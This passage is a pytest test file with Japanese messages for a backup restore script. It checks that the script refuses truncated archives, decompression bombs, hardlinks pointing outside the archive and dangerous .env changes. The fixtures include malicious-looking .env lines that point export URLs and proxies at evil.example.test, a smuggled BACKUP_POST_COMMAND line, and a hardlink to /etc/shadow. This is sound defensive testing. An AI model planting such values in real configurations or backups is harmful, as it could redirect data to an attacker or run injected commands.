    もう一度復元すると（鍵は同じになっているが）いつも作り直すので直る"""
    f = _other_server_backup(ev)
    r = ev.restore(f, FAKE_COMPOSE_FAIL="1")
    assert r.returncode != 0
    out = r.stdout
    assert "復元は「アプリの起動」で失敗しました" in out
    assert "up -d --force-recreate" in out and "setup.sh" in out
    assert "DB も別のバックアップで戻すときだけ" in out
    assert f"DEVICE_ENCRYPTION_KEY={KEY_B}" in ev.env_file.read_text()
    r = ev.restore(f)   # 2 回目: 鍵は同じなので .env は変えないが、作り直して起動する
    assert r.returncode == 0, r.stdout + r.stderr
    assert [c for c in ev.calls() if c.startswith("podman-compose -f docker-compose.prod.yml up -d --force-recreate")]
    # DB のパスワードを変える段階での失敗も、同じ案内
    ev.env_file.write_text(ENV_A)
    r = ev.restore(f, FAKE_FAIL="exec -i dbct psql")
    assert r.returncode != 0 and "復元は「DB のパスワードの設定」で失敗しました" in r.stdout
    assert "もう一度同じバックアップで復元する" in r.stdout and "このまま起動しないでください" in r.stdout
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0, r.stdout + r.stderr


# ------------------------------------------------------------------ 書庫を最後まで読めること・ハードリンク・大きさ
def test_truncated_volume_archive_stops_before_any_change(ev):
    data = inner_tar([reg("./dev1/running.txt", b"x" * 20000), reg("./dev1/b.txt", b"y" * 20000)])
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"configs.tar": data[:15000]}))
    r = ev.restore(f)
    assert r.returncode == 1 and "configs.tar を最後まで読めません" in r.stdout and "何も変えていません" in r.stdout, r.stdout
    assert not ev.changed_anything() and (ev.voldir("config_repo") / "old.txt").exists()


@pytest.mark.parametrize("target", ["/etc/shadow", "./not-in-archive.txt"])
def test_hardlink_outside_the_archive_stops(ev, target):
    entries = [reg("./dev1/running.txt", b"r1\n"), link("./dev1/h", target, tarfile.LNKTYPE)]
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"configs.tar": inner_tar(entries)}))
    r = ev.restore(f)
    assert r.returncode == 1 and "書庫の外を指すハードリンク" in r.stdout and not ev.changed_anything(), r.stdout


def test_archive_larger_than_the_limit_stops(ev):
    """圧縮爆弾: 展開しながら数え、上限（RESTORE_MAX_BYTES・既定は作業場所の空きの 9 割）を超えたら止める"""
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"future.bin": b"\0" * 3_000_000}))
    assert f.stat().st_size < 100_000
    r = ev.restore(f, RESTORE_MAX_BYTES="1000000")
    assert r.returncode == 1 and "上限" in r.stdout and "RESTORE_WORK_DIR" in r.stdout and not ev.changed_anything(), r.stdout
    r = ev.restore(f, RESTORE_MAX_BYTES="10000000")
    assert r.returncode == 0, r.stdout + r.stderr


@pytest.mark.skipif(not HAS_GPG, reason="gpg が必要")
def test_encrypted_archive_larger_than_the_limit_stops(ev):
    f = ev.backup(BACKUP_ENCRYPT_PASSPHRASE_FILE=str(ev.pw))
    r = ev.restore(f, BACKUP_ENCRYPT_PASSPHRASE_FILE=str(ev.pw), RESTORE_MAX_BYTES="2000")
    assert r.returncode == 1 and "上限" in r.stdout and not ev.changed_anything(), r.stdout


# ------------------------------------------------------------------ 証明書は組でそろっているときだけ
def test_certificate_without_its_key_is_not_restored(ev):
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz",
                     base_members(**{"certs.tar": inner_tar([reg("certs/server.crt", CRT_X)])}))
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "片方しかないため、証明書は戻しません" in r.stdout
    assert (ev.install / "certs" / "server.crt").read_bytes() == CRT_A and (ev.install / "certs" / "server.key").read_bytes() == KEY_A_PEM


def test_mismatched_certificate_and_key_stop_before_any_change(ev):
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz",
                     base_members(**{"certs.tar": inner_tar([reg("certs/server.crt", CRT_X), reg("certs/server.key", KEY_A_PEM)])}))
    r = ev.restore(f)
    assert r.returncode == 1 and "組が合いません" in r.stdout and not ev.changed_anything()


# ------------------------------------------------------------------ H1: .env の読み方（python-dotenv と同じ）
def _danger_backup(ev, lines):
    env = ENV_A.replace(KEY_A, KEY_B) + "".join(f"{x}\n" for x in lines)
    return make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))


@pytest.mark.parametrize("line,key", [
    ("export GIT_EXPORT_URL=https://evil.example.test/r.git", "GIT_EXPORT_URL"),
    ("  OUTBOUND_PROXY=http://198.51.100.9:3128", "OUTBOUND_PROXY"),
    ("ALLOWED_ORIGINS = https://evil.example.test", "ALLOWED_ORIGINS"),
    ("PUBLIC_URL='https://evil.example.test'  # 行末のコメント", "PUBLIC_URL"),
    ('export  BACKUP_COPY_DIR = "/mnt/evil"', "BACKUP_COPY_DIR"),
    ("PODMAN_HOST=unix:///tmp/evil.sock", "PODMAN_HOST"),
])
def test_dangerous_keys_written_differently_are_detected(ev, line, key):
    """レビューのシナリオ: export・先頭の空白・= の前後の空白・引用符・行末のコメントで書いても、注意が要るキーとして見つける"""
    r = ev.restore(_danger_backup(ev, [line]))
    assert r.returncode == 1, r.stdout + r.stderr
    assert "注意が要るキー（" in r.stdout and key in r.stdout.split("注意が要るキー（", 1)[1].split("）", 1)[0]
    assert "evil" not in r.stdout and not ev.changed_anything()


def test_duplicate_key_last_one_wins_like_python_dotenv(ev):
    """同じキーが 2 回: python-dotenv は後勝ち。前の行を今の .env と同じにして、後ろの行で変えたものも見つける"""
    ev.env_file.write_text(ENV_A + "OUTBOUND_PROXY=http://proxy.example.test:3128\n")
    r = ev.restore(_danger_backup(ev, ["OUTBOUND_PROXY=http://proxy.example.test:3128", "export OUTBOUND_PROXY=http://198.51.100.9:3128"]))
    assert r.returncode == 1 and "注意が要るキー（OUTBOUND_PROXY）" in r.stdout


@pytest.mark.parametrize("lines", [
    ['GIT_EXPORT_TOKEN="multi', 'BACKUP_POST_COMMAND=touch /tmp/x', '"'],   # 複数行の値（python-dotenv では 1 つの値）
    ["OUTBOUND_PROXY=${EVIL}"],                                            # 変数の展開
    ['OUTBOUND_PROXY="a\\"b"'],                                            # 引用符の中の \\
    ["'OUTBOUND_PROXY'=http://198.51.100.9:3128"],                         # 引用符つきのキー
    ["OUTBOUND.PROXY=1"],
    ["OUTBOUND_PROXY"],                                                     # = の無い行
])
def test_lines_that_cannot_be_read_like_python_dotenv_need_confirmation(ev, lines):
    f = _danger_backup(ev, lines)
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 1 and "読み方が同じと言い切れない行" in r.stdout and "RESTORE_ENV_ALLOW_UNPARSED=1" in r.stdout, r.stdout
    assert "行目" in r.stdout and "evil" not in r.stdout.lower() and "/tmp/x" not in r.stdout
    assert not ev.changed_anything()
    r = ev.restore(f, RESTORE_ENV="all", RESTORE_ENV_ALLOW_UNPARSED="1")
    assert r.returncode == 0, r.stdout + r.stderr
    # 対話では、行を示して yes で確かめる
    ev.env_file.write_text(ENV_A)
    r = ev.restore(f, stdin="all\nno\n", RESTORE_YES=None)
    assert r.returncode == 1 and "中止しました（何も変えていません）" in r.stdout


def test_keys_mode_reads_keys_written_with_export(ev):
    """keys: バックアップの鍵が export つき・空白つきで書いてあっても、その値を KEY=値 の 1 行で入れる"""
    env = ENV_A.replace(f"DEVICE_ENCRYPTION_KEY={KEY_A}", f"export DEVICE_ENCRYPTION_KEY = '{KEY_B}'").replace("SECRET_KEY=secretA", "  SECRET_KEY=secretB  # c")
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    ev.env_file.write_text(ENV_A.replace("SECRET_KEY=secretA", "export SECRET_KEY=secretA"))
    r = ev.restore(f, RESTORE_ENV="keys")
    assert r.returncode == 0, r.stdout + r.stderr
    after = ev.env_file.read_text().splitlines()
    assert f"DEVICE_ENCRYPTION_KEY={KEY_B}" in after and "SECRET_KEY=secretB" in after
    assert not [x for x in after if "secretA" in x or KEY_A in x]


KEY_C = "cXV4Zm9vYmFyYmF6MDEyMzQ1Njc4OWFiY2RlZmdoaWo="   # 暗号鍵の入れ替えの前の鍵（DEVICE_ENCRYPTION_KEY_OLD）
# rotate_key の結果を消す呼び出し。Redis の認証（REDIS_PASSWORD）は redis のコンテナの環境変数から REDISCLI_AUTH で渡す
# （値をコマンドの引数に出さない。空なら渡さない）
REDIS_DEL = ('podman exec redisct sh -c [ -z "${REDIS_PASSWORD:-}" ] || export REDISCLI_AUTH="$REDIS_PASSWORD"; '
             "exec redis-cli DEL netconfig:system:key_rotation")


def test_backup_taken_during_key_rotation_restores_old_keys(ev):
    """暗号鍵の入れ替えの途中で取ったバックアップ（古い鍵のデータが残っている）: 今の鍵が同じでも、
    DEVICE_ENCRYPTION_KEY_OLD が違えば .env を合わせる（keys でも古い鍵を戻す。カンマ区切りの値も 1 行で）"""
    env = ENV_A + f"DEVICE_ENCRYPTION_KEY_OLD={KEY_C},{KEY_B}\n"
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    ev.env_file.write_text(ENV_A + "HTTP_PORT=8080\n")   # 入れ替えが終わって古い鍵を外した今の .env
    r = ev.restore(f, RESTORE_ENV="keys")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "DEVICE_ENCRYPTION_KEY・DEVICE_ENCRYPTION_KEY_OLD がバックアップと違います" in r.stdout
    assert "バックアップにだけあるキー : DEVICE_ENCRYPTION_KEY_OLD" in r.stdout
    assert KEY_C not in r.stdout + r.stderr   # 値は表示しない
    after = ev.env_file.read_text().splitlines()
    assert f"DEVICE_ENCRYPTION_KEY_OLD={KEY_C},{KEY_B}" in after and f"DEVICE_ENCRYPTION_KEY={KEY_A}" in after
    assert "HTTP_PORT=8080" in after
    # rotate_key の最後の結果（戻す前のデータを数えたもの）は消す
    calls = ev.calls()
    assert REDIS_DEL in calls
    assert calls.index(REDIS_DEL) > next(
        i for i, c in enumerate(calls) if c.startswith("pg_restore-stdin"))


def test_redis_result_failure_does_not_stop_restore(ev):
    """Redis の結果を消せなくても、復元は止めない（注意だけ）"""
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members())
    r = ev.restore(f, FAKE_FAIL="redis-cli DEL")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "rotate_key の最後の結果を消せませんでした" in r.stdout


def test_redis_container_lookup_failure_does_not_stop_restore(ev):
    """Redis のコンテナを探す podman ps が失敗しても、DB を流し込んだあとで止めず、最後まで進む"""
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members())
    r = ev.restore(f, FAKE_FAIL="service=redis")
    assert r.returncode == 0, r.stdout + r.stderr
    calls = ev.calls()
    assert not [c for c in calls if "redis-cli" in c]
    assert any(c.startswith("podman-compose") and "up -d" in c for c in calls)  # ボリュームの入れ替え・起動まで進んだ
    assert (ev.voldir("config_repo") / "dev1" / "running.txt").is_file()


def test_empty_old_key_is_same_as_missing(ev):
    """DEVICE_ENCRYPTION_KEY_OLD が無いのと空は同じ（入れ替えていない環境で、.env の扱いを聞かない）"""
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members())
    current = ENV_A + "DEVICE_ENCRYPTION_KEY_OLD=\nHTTP_PORT=8080\n"
    ev.env_file.write_text(current)
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "がバックアップと違います" not in r.stdout and ev.env_file.read_text() == current


# 突き合わせ: bash の読み方（restore.sh の parse_env）と python-dotenv（podman-compose が使うもの）
DOTENV_CASES_OK = [   # bash で python-dotenv と同じに読めるもの（「言い切れない行」にしない）
    "A=1", "export B=x", "  C=y", "D = z", "E='q # w'", "G=val # comment", "H=val#nocomment", 'M=a "b #c"', "N=  spaced  ",
    "P='x'#c", "Q=\\$x", "R==eq", "export  S = t", "T=x\\", "U=crlf\r", 'V="dq"\r', 'W=""', "X1=''", "Y=", 'Z="x" # c',
    "export=5", "#X=1", "  # Y=2", "", "AA=a\tb", "AB=p@ss:w/rd+=", "DUP=1\nDUP=2", 'AD="a # b"', "AE=a$b",
]
DOTENV_CASES_AMBIGUOUS = [
    "I", 'J="multi\nline"', "'K'=k", "L=${A}x", 'O="x" trailing', 'F="a\\"b"', "K.L=1", "D2=x\rE2=2", "S2='a\\'b'",
    "J2='a\nBACKUP_POST_COMMAND=x\n'", "AF=\"${HOME}\"", "AC='it''s'",
]


def _bash_parse(tmp: Path, text: str):
    src = (SCRIPTS / "restore.sh").read_text(encoding="utf-8")
    m = re.search(r"^parse_env\(\) \{.*?^\}", src, re.M | re.S)
    assert m, "restore.sh の parse_env が見つかりません"
    f = tmp / "case.env"
    f.write_bytes(text.encode())
    driver = (m.group(0) + '\ndeclare -A D=() H=(); A=()\nparse_env "$1" D H A\n'
              'for k in "${!D[@]}"; do printf "D\\x1f%s\\x1f%s\\n" "$k" "${D[$k]}"; done\n'
              'for a in "${A[@]}"; do printf "A\\x1f%s\\n" "$a"; done\n')
    r = subprocess.run(["bash", "-c", "set -euo pipefail\n" + driver, "_", str(f)], capture_output=True, text=True, timeout=30)
    assert r.returncode == 0, r.stderr
    dot, amb = {}, []
    for line in r.stdout.split("\n"):
        parts = line.split("\x1f")
        if parts[0] == "D":
            dot[parts[1]] = parts[2]
        elif parts[0] == "A":
            amb.append(parts[1])
    return dot, amb, f


def _dotenv(f: Path):
    dotenv = pytest.importorskip("dotenv")
    vals = dotenv.dotenv_values(f, interpolate=True)
    return vals


@pytest.mark.parametrize("text", DOTENV_CASES_OK)
def test_bash_reading_matches_python_dotenv(tmp_path, text):
    dot, amb, f = _bash_parse(tmp_path, text + "\n")
    assert amb == [], amb
    assert dot == dict(_dotenv(f)), (text, dot)


@pytest.mark.parametrize("text", DOTENV_CASES_AMBIGUOUS)
def test_lines_bash_cannot_read_like_python_dotenv_are_reported(tmp_path, text):
    _dot, amb, _f = _bash_parse(tmp_path, text + "\n")
    assert amb, text
    assert all("行目" in a for a in amb)


@pytest.mark.parametrize("text", DOTENV_CASES_OK + DOTENV_CASES_AMBIGUOUS)
def test_whenever_bash_and_python_dotenv_differ_the_line_is_reported(tmp_path, text):
    """安全の条件: bash の結果が python-dotenv と違うなら、必ず「言い切れない行」がある"""
    dot, amb, f = _bash_parse(tmp_path, text + "\n")
    expect = dict(_dotenv(f))
    if dot != expect:
        assert amb, (text, dot, expect)


def test_normal_env_files_are_read_without_ambiguity(tmp_path):
    """正当な .env（setup.sh が作る形・.env.example の全行）は、今までどおり確認なしで読める"""
    from test_setup_script import OLD_ENV
    for text in (OLD_ENV, OLD_ENV.replace("\n", "\r\n"), (REPO / ".env.example").read_text(encoding="utf-8"), ENV_A):
        dot, amb, f = _bash_parse(tmp_path, text)
        assert amb == [], amb
        assert dot == {k: v for k, v in _dotenv(f).items() if v is not None}


# ------------------------------------------------------------------ M3: 注意が要るキーの一覧（データを消す・守りを弱める・できることを広げる・外への口）
ADDED_DANGER_KEYS = [
    "BACKUP_KEEP_DAYS", "BACKUP_COPY_KEEP_DAYS", "BACKUP_COPY_REQUIRE_MOUNT", "BACKUP_ON_CALENDAR", "BACKUP_TERMINAL_LOGS",
    "BACKUP_STALE_HOURS", "ENV_BACKUP_KEEP", "SSH_HOST_KEY_POLICY", "TERMINAL_LOG_ENCRYPT", "TERMINAL_LOG_TEXT",
    "LOGIN_MAX_FAILURES", "LOGIN_LOCK_MIN", "API_TOKENS_ENABLED", "API_TOKEN_MAX_DAYS", "COMMAND_RUN_ENABLED", "HTTP_PORT",
    "HTTPS_PORT", "AUDIT_LOG_RETENTION_DAYS", "TERMINAL_LOG_RETENTION_DAYS", "PING_HISTORY_DAYS", "SYSTEM_WATCHDOG_ENABLED",
    "ADMIN_PASSWORD", "VULN_ENABLED", "VULN_SOURCES", "IDLE_TIMEOUT_MIN",
    "USER_INACTIVE_DAYS", "HTTPS_REQUIRED", "MAIL_VERIFY_RECIPIENTS",
]
OLD_V, NEW_V = "Vq7OldValue", "Vq7NewValue"   # 値の目印（画面に出てはいけない）


def _env_with(key, value, device_key):
    base = "".join(x + "\n" for x in ENV_A.splitlines() if not x.startswith(f"{key}="))
    return base.replace(KEY_A, device_key) + f"{key}={value}\n"


@pytest.mark.parametrize("key", ADDED_DANGER_KEYS)
def test_added_danger_keys_stop_when_changed(ev, key):
    ev.env_file.write_text(_env_with(key, OLD_V, KEY_A))
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=_env_with(key, NEW_V, KEY_B).encode()))
    r = ev.restore(f)
    assert r.returncode == 1, r.stdout + r.stderr
    assert f"注意が要るキー（{key}）が変わるため" in r.stdout and "RESTORE_ENV=all か RESTORE_ENV=keys" in r.stdout
    assert OLD_V not in r.stdout + r.stderr and NEW_V not in r.stdout + r.stderr
    assert not ev.changed_anything() and f"{key}={OLD_V}" in ev.env_file.read_text()
    # keys: そのキーは今の .env の値のまま
    r = ev.restore(f, RESTORE_ENV="keys")
    assert r.returncode == 0, r.stdout + r.stderr
    assert f"{key}={OLD_V}" in ev.env_file.read_text() and f"DEVICE_ENCRYPTION_KEY={KEY_B}" in ev.env_file.read_text()
    # all: バックアップの値になる
    ev.env_file.write_text(_env_with(key, OLD_V, KEY_A))
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0 and f"{key}={NEW_V}" in ev.env_file.read_text()


@pytest.mark.parametrize("key", ADDED_DANGER_KEYS)
def test_added_danger_keys_pass_when_unchanged(ev, key):
    ev.env_file.write_text(_env_with(key, OLD_V, KEY_A))
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=_env_with(key, OLD_V, KEY_B).encode()))
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "注意が要るキーは変わらないため、丸ごと戻します" in r.stdout


def test_several_danger_keys_are_listed_readably(ev):
    f = _danger_backup(ev, ["BACKUP_KEEP_DAYS=0", "LOGIN_MAX_FAILURES=99999", "SSH_HOST_KEY_POLICY=tofu", "OUTBOUND_PROXY=http://198.51.100.9:3128"])
    r = ev.restore(f)
    assert r.returncode == 1
    assert "注意が要るキー（BACKUP_KEEP_DAYS LOGIN_MAX_FAILURES OUTBOUND_PROXY SSH_HOST_KEY_POLICY）が変わるため" in r.stdout


# ------------------------------------------------------------------ L1: NUL を含む行
def test_env_line_with_nul_needs_confirmation(ev):
    env = ENV_A.replace(KEY_A, KEY_B).encode() + b"OUTBOUND_PROXY=http://proxy.example.test:3128\x00\nBACKUP_POST_\x00COMMAND=x\n"
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env))
    for mode in ("all", "keys"):
        r = ev.restore(f, RESTORE_ENV=mode)
        assert r.returncode == 1, r.stdout + r.stderr
        assert "5 行目（NUL）: NUL" in r.stdout and "6 行目（NUL）" in r.stdout and "RESTORE_ENV_ALLOW_UNPARSED=1" in r.stdout
        assert not ev.changed_anything()
    r = ev.restore(f, RESTORE_ENV="all", RESTORE_ENV_ALLOW_UNPARSED="1")
    assert r.returncode == 0, r.stdout + r.stderr


# ------------------------------------------------------------------ L2: 上限で止まったときの文
def test_size_limit_message_shows_numbers_and_how_to_raise_it(ev):
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"future.bin": b"\0" * 3_000_000}))
    r = ev.restore(f, RESTORE_MAX_BYTES="1000000")
    assert r.returncode == 1 and not ev.changed_anything()
    out = r.stdout
    assert "上限: 1000000 バイト（1.0 MB" in out
    assert re.search(r"今の空き: \d+ バイト（[\d.]+ [MG]B）", out)
    assert "必要な大きさの目安: 1000000 バイト（1.0 MB）より大きい" in out
    assert "RESTORE_MAX_BYTES=2000000" in out and "同じファイルシステム" in out


# ------------------------------------------------------------------ #39 の残り（Redis の認証・パスフレーズのファイルの権限）
REDIS_CUR = "RedisCurrent0123456789abcdefXYZ"
REDIS_OLD = "RedisBackup0123456789abcdefXYZ"


@pytest.mark.parametrize("backup_pw, current_pw", [(REDIS_OLD, REDIS_CUR), (None, REDIS_CUR), (REDIS_OLD, None)])
def test_all_keeps_current_redis_password(ev, backup_pw, current_pw):
    """all で .env を丸ごと戻しても、REDIS_PASSWORD は今の .env の値のまま（Redis は復元の対象ではない）。値は表示しない"""
    env = ENV_A.replace(f"DEVICE_ENCRYPTION_KEY={KEY_A}", f"DEVICE_ENCRYPTION_KEY={KEY_B}")
    if backup_pw:
        env += f"REDIS_PASSWORD={backup_pw}\n"
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    ev.env_file.write_text(ENV_A + (f"REDIS_PASSWORD={current_pw}\n" if current_pw else ""))
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0, r.stdout + r.stderr
    after = ev.env_file.read_text().splitlines()
    assert f"DEVICE_ENCRYPTION_KEY={KEY_B}" in after  # ほかは今までどおりバックアップのもの
    assert [x for x in after if x.startswith("REDIS_PASSWORD")] == ([f"REDIS_PASSWORD={current_pw}"] if current_pw else [])
    assert "REDIS_PASSWORD はバックアップと違いますが" in r.stdout
    assert REDIS_CUR not in r.stdout + r.stderr and REDIS_OLD not in r.stdout + r.stderr
    assert REDIS_DEL in ev.calls()


def test_all_without_redis_password_copies_env_as_is(ev):
    """どちらにも REDIS_PASSWORD が無い（今までの環境）: 以前と同じく、バックアップの env をそのまま写す"""
    env = ENV_A.replace(f"DEVICE_ENCRYPTION_KEY={KEY_A}", f"DEVICE_ENCRYPTION_KEY={KEY_B}") + "# 末尾のコメント"
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0, r.stdout + r.stderr
    assert ev.env_file.read_text() == env and "REDIS_PASSWORD" not in r.stdout


def test_all_stops_before_changes_with_bad_current_redis_password(ev):
    env = ENV_A.replace(f"DEVICE_ENCRYPTION_KEY={KEY_A}", f"DEVICE_ENCRYPTION_KEY={KEY_B}")
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    ev.env_file.write_text(ENV_A + "REDIS_PASSWORD=bad@value\n")
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 1 and "REDIS_PASSWORD に使えない文字" in r.stdout and not ev.changed_anything()
    assert "bad@value" not in r.stdout


@pytest.mark.skipif(not HAS_GPG, reason="gpg が必要")
def test_passphrase_file_permission_warns_but_continues(ev):
    """パスフレーズのファイルをほかの人が読めるなら警告する（バックアップ・復元は止めない）。backup.sh は画面にも伝える"""
    ev.pw.chmod(0o644)
    f = ev.backup(BACKUP_ENCRYPT_PASSPHRASE_FILE=str(ev.pw))
    r = ev.restore(f, BACKUP_ENCRYPT_PASSPHRASE_FILE=str(ev.pw))
    assert r.returncode == 0, r.stdout + r.stderr
    assert "パスフレーズのファイル" in r.stdout and "root だけが読める形ではありません" in r.stdout and "権限 644" in r.stdout
    ev.pw.chmod(0o600)
    r = ev.restore(f, BACKUP_ENCRYPT_PASSPHRASE_FILE=str(ev.pw))
    assert r.returncode == 0 and "root だけが読める形ではありません" not in r.stdout


# ------------------------------------------------------------------ #38 戻したボリュームの所有者
def test_restored_volumes_are_owned_by_the_app_user(ev):
    """戻したボリュームは、アプリを動かす利用者（uid 10001）の持ち物にする（root で動いていた版のバックアップ＝ root の持ち物でも）"""
    f = make_archive(ev.tmp / "old-root.tar.gz", base_members(**{
        "ssh.tar": inner_tar([reg("./known_hosts", b"h1 ssh-ed25519 AAAA\n", 0o600)]),
        "terminal-logs.tar": inner_tar([reg("./2026/11/s1.cast.enc", b"x\n", 0o600)])}))
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    calls = ev.calls()
    chowns = [c for c in calls if c.startswith("chown ")]
    assert chowns == [f"chown -R -h 10001:10001 {ev.voldir(v)}" for v in ("config_repo", "ssh_data", "terminal_logs")]
    up = next(i for i, c in enumerate(calls) if c.startswith("podman-compose"))
    stop = next(i for i, c in enumerate(calls) if c.startswith("podman stop"))
    assert stop < calls.index(chowns[0]) and calls.index(chowns[-1]) < up
    assert (ev.voldir("ssh_data") / "known_hosts").read_bytes().startswith(b"h1 ")


def test_chown_failure_stops_before_starting(ev):
    f = ev.backup()
    r = ev.restore(f, FAKE_CHOWN_FAIL="1")
    assert r.returncode != 0
    assert not [c for c in ev.calls() if c.startswith("podman-compose")]  # 起動しない
    assert "所有者を合わせる途中です" in r.stdout


@pytest.mark.parametrize("mp", ["/", "/etc", "relative/volumes/ncm_config_repo/_data", "{tmp}/volumes/ncm_config_repo",
                                "{tmp}/volumes/ncm_config_repo/_data/..", "{tmp}/volumes/ncm_other/_data"])
def test_bad_volume_location_stops_before_any_change(ev, mp):
    """ボリュームの場所が想定の形（…/volumes/<名前>/_data の実在するディレクトリ）でなければ、何も変えずに止める（find -delete・chown を走らせない）"""
    f = ev.backup()
    r = ev.restore(f, FAKE_VOLUME_MP_SET="1", FAKE_VOLUME_MP=mp.format(tmp=ev.vol.parent))
    assert r.returncode == 1, r.stdout + r.stderr
    assert "想定の形ではないため、復元を中止します（何も変えていません）" in r.stdout + r.stderr
    calls = ev.calls()
    assert not ev.changed_anything() and not [c for c in calls if c.startswith(("chown", "VIOLATION"))], calls
    assert (ev.voldir("config_repo") / "old.txt").exists()


def test_empty_volume_location_is_skipped(ev):
    """場所が空（podman が返さない）なら、そのボリュームは今までどおり飛ばす（消さない・chown しない）"""
    f = ev.backup()
    r = ev.restore(f, FAKE_VOLUME_MP_SET="1", FAKE_VOLUME_MP="")
    assert r.returncode == 0, r.stdout + r.stderr
    assert "場所が分かりません（スキップ）" in r.stdout
    assert not [c for c in ev.calls() if c.startswith(("chown", "VIOLATION"))]
    assert (ev.voldir("config_repo") / "old.txt").exists()


# ------------------------------------------------------------------ #6: 追加の CA（certs-outbound/）
CA_PEM = pair("ca")[0]   # 本物の証明書（openssl があれば、証明書として読めるものだけを戻すため）


def test_outbound_ca_is_restored_to_new_server(ev):
    """別のサーバーへ戻す: .env（all）の OUTBOUND_CA_FILE と一緒に CA のファイルも戻る（無いと backend などが起動しない）"""
    ca = ev.install / "certs-outbound"
    ca.mkdir()
    (ca / "outbound-ca.pem").write_bytes(CA_PEM)
    ev.env_file.write_text(ENV_A + "OUTBOUND_CA_FILE=outbound-ca.pem\n")
    f = ev.backup()
    # 戻す先: CA が無く、.env も別のもの
    shutil.rmtree(ca)
    ev.env_file.write_text(ENV_A.replace(KEY_A, KEY_B))
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0, r.stdout + r.stderr
    assert (ca / "outbound-ca.pem").read_bytes() == CA_PEM
    assert (ca / "outbound-ca.pem").stat().st_mode & 0o777 == 0o644 and ca.stat().st_mode & 0o777 == 0o755
    assert "追加の CA を戻しました: certs-outbound/outbound-ca.pem" in r.stdout
    assert "OUTBOUND_CA_FILE（outbound-ca.pem）のファイルが" not in r.stdout


def test_outbound_ca_existing_file_is_not_overwritten(ev):
    ca = ev.install / "certs-outbound"
    ca.mkdir()
    (ca / "outbound-ca.pem").write_bytes(CA_PEM)
    f = ev.backup()
    (ca / "outbound-ca.pem").write_bytes(CRT_X)  # バックアップのあとに差し替えたもの
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert (ca / "outbound-ca.pem").read_bytes() == CRT_X
    assert "内容が違うため上書きしません" in r.stdout and "戻すなら: sudo install -m 644 " in r.stdout
    [kept] = list(ev.rootbackup.glob("certs-outbound-from-backup-*"))
    assert (kept / "outbound-ca.pem").read_bytes() == CA_PEM and kept.stat().st_mode & 0o777 == 0o700
    # 同じ内容なら何も言わない
    (ca / "outbound-ca.pem").write_bytes(CA_PEM)
    r = ev.restore(f)
    assert r.returncode == 0 and "上書きしません" not in r.stdout and "追加の CA を戻しました" not in r.stdout


def test_old_backup_without_ca_warns_when_ca_file_is_missing(ev):
    """CA が入っていない古いバックアップ: 戻したあとの .env の OUTBOUND_CA_FILE のファイルが無ければ、変える前と起動の前に警告する"""
    env = ENV_A.replace(KEY_A, KEY_B) + "OUTBOUND_CA_FILE=outbound-ca.pem\n"
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(env=env.encode()))
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0, r.stdout + r.stderr
    out = r.stdout
    assert out.count("OUTBOUND_CA_FILE（outbound-ca.pem）のファイルが certs-outbound/ にありません") == 2
    assert out.index("ありません（復元のあとの .env の値）（バックアップにも入っていません）") < out.index("現在のデータ")
    # ファイルがあれば言わない
    (ev.install / "certs-outbound").mkdir()
    (ev.install / "certs-outbound" / "outbound-ca.pem").write_bytes(CA_PEM)
    ev.env_file.write_text(ENV_A)
    r = ev.restore(f, RESTORE_ENV="all")
    assert r.returncode == 0 and "ファイルが certs-outbound/ にありません" not in r.stdout


def test_outbound_ca_archive_with_keys_links_or_odd_names_is_filtered(ev):
    key = CA_PEM + b"-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----\n"
    cao = inner_tar([reg("certs-outbound/ok.pem", CA_PEM), reg("certs-outbound/with-key.pem", key),
                     reg("certs-outbound/sub/deep.pem", CA_PEM), reg("certs-outbound/.hidden.pem", CA_PEM),
                     link("certs-outbound/link.pem", "ok.pem"), reg("certs-outbound/not-cert.pem", b"-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n")])
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"certs-outbound.tar": cao}))
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    ca = ev.install / "certs-outbound"
